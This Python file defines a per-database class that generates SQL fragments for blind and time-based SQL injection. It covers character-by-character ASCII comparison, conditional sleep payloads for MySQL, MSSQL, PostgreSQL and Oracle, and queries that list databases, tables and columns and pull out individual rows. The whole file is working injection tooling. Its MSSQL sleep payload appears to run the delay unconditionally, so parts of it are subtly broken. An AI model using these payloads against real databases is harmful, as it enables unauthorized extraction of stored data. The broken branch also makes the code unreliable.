class DBMS:
    """Per-DBMS SQL expression builders."""

    def __init__(self, name: str):
        self.name = name.lower()

    def substr(self, expr: str, pos: int, length: int = 1) -> str:
        if self.name == "mssql":
            return f"SUBSTRING({expr},{pos},{length})"
        return f"SUBSTR({expr},{pos},{length})"

    def ascii_expr(self, expr: str) -> str:
        if self.name == "sqlite":
            return f"UNICODE({expr})"
        return f"ASCII({expr})"

    def cmp_op(self, expr: str, value: int) -> str:
        return f"{self.ascii_expr(expr)} > {value}"

    def concat(self, *parts: str) -> str:
        if self.name == "mssql":
            return " + ".join(parts)
        if self.name == "mysql":
            return "CONCAT(" + ",".join(parts) + ")"
        return " || ".join(parts)

    def sleep_expr(self, seconds: int) -> str:
        """Return SQL expression that sleeps `seconds` on truthy condition."""
        if self.name == "mssql":
            return f"(SELECT CASE WHEN ({{cond}}) THEN 1 ELSE 0 END) * 1;WAITFOR DELAY '0:0:{seconds}'--"
        if self.name == "oracle":
            return f"(SELECT CASE WHEN ({{cond}}) THEN 1 ELSE 0 END FROM dual WHERE ({{cond}}) AND DBMS_PIPE.RECEIVE_MESSAGE('a', {seconds}) IS NULL)"
        if self.name == "postgres":
            return f"CASE WHEN ({{cond}}) THEN pg_sleep({seconds}) ELSE pg_sleep(0) END"
        if self.name == "mysql":
            return f"IF(({{cond}}),SLEEP({seconds}),0)"
        return f"CASE WHEN ({{cond}}) THEN 1 ELSE 0 END"  # sqlite has no sleep

    def version_expr(self) -> str:
        return {
            "sqlite": "sqlite_version()",
            "mysql": "VERSION()",
            "mssql": "@@VERSION",
            "postgres": "VERSION()",
            "oracle": "(SELECT banner FROM v$version WHERE ROWNUM=1)",
        }.get(self.name, "sqlite_version()")

    def user_expr(self) -> str:
        return {
            "sqlite": "'sqlite'",
            "mysql": "CURRENT_USER()",
            "mssql": "SYSTEM_USER",
            "postgres": "CURRENT_USER",
            "oracle": "USER",
        }.get(self.name, "'sqlite'")

    def dbs_expr(self) -> str:
        return {
            "mysql": "(SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata)",
            "mssql": "(SELECT STRING_AGG(name, ',') FROM sys.databases)",
            "postgres": "(SELECT string_agg(datname, ',') FROM pg_database)",
            "oracle": "(SELECT LISTAGG(username, ',') WITHIN GROUP (ORDER BY username) FROM all_users)",
            "sqlite": "'main'",
        }.get(self.name, "'main'")

    def tables_expr(self) -> str:
        return {
            "sqlite": "(SELECT GROUP_CONCAT(name, ',') FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%')",
            "mysql": "(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())",
            "mssql": "(SELECT STRING_AGG(name, ',') FROM sys.tables)",
            "postgres": "(SELECT string_agg(tablename, ',') FROM pg_tables WHERE schemaname='public')",
            "oracle": "(SELECT LISTAGG(table_name, ',') WITHIN GROUP (ORDER BY table_name) FROM user_tables)",
        }.get(self.name, "(SELECT GROUP_CONCAT(name, ',') FROM sqlite_master WHERE type='table')")

    def columns_expr(self, table: str) -> str:
        return {
            "sqlite": f"(SELECT GROUP_CONCAT(name, ',') FROM pragma_table_info('{table}'))",
            "mysql": f"(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='{table}')",
            "mssql": f"(SELECT STRING_AGG(name, ',') FROM sys.columns WHERE object_id=OBJECT_ID('{table}'))",
            "postgres": f"(SELECT string_agg(column_name, ',') FROM information_schema.columns WHERE table_name='{table}')",
            "oracle": f"(SELECT LISTAGG(column_name, ',') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name=UPPER('{table}'))",
        }.get(self.name, f"(SELECT GROUP_CONCAT(name, ',') FROM pragma_table_info('{table}'))")

    def data_expr(self, table: str, column: str, row: int) -> str:
        # row is 0-based; oracle/mssql use different row-limiting
        if self.name == "mysql":
            return f"(SELECT {column} FROM {table} LIMIT 1 OFFSET {row})"
        if self.name == "mssql":
            return f"(SELECT {column} FROM {table} ORDER BY (SELECT NULL) OFFSET {row} ROWS FETCH NEXT 1 ROWS ONLY)"
        if self.name == "oracle":
            return f"(SELECT {column} FROM {table} OFFSET {row} ROWS FETCH NEXT 1 ROWS ONLY)"
        return f"(SELECT {column} FROM {table} LIMIT 1 OFFSET {row})"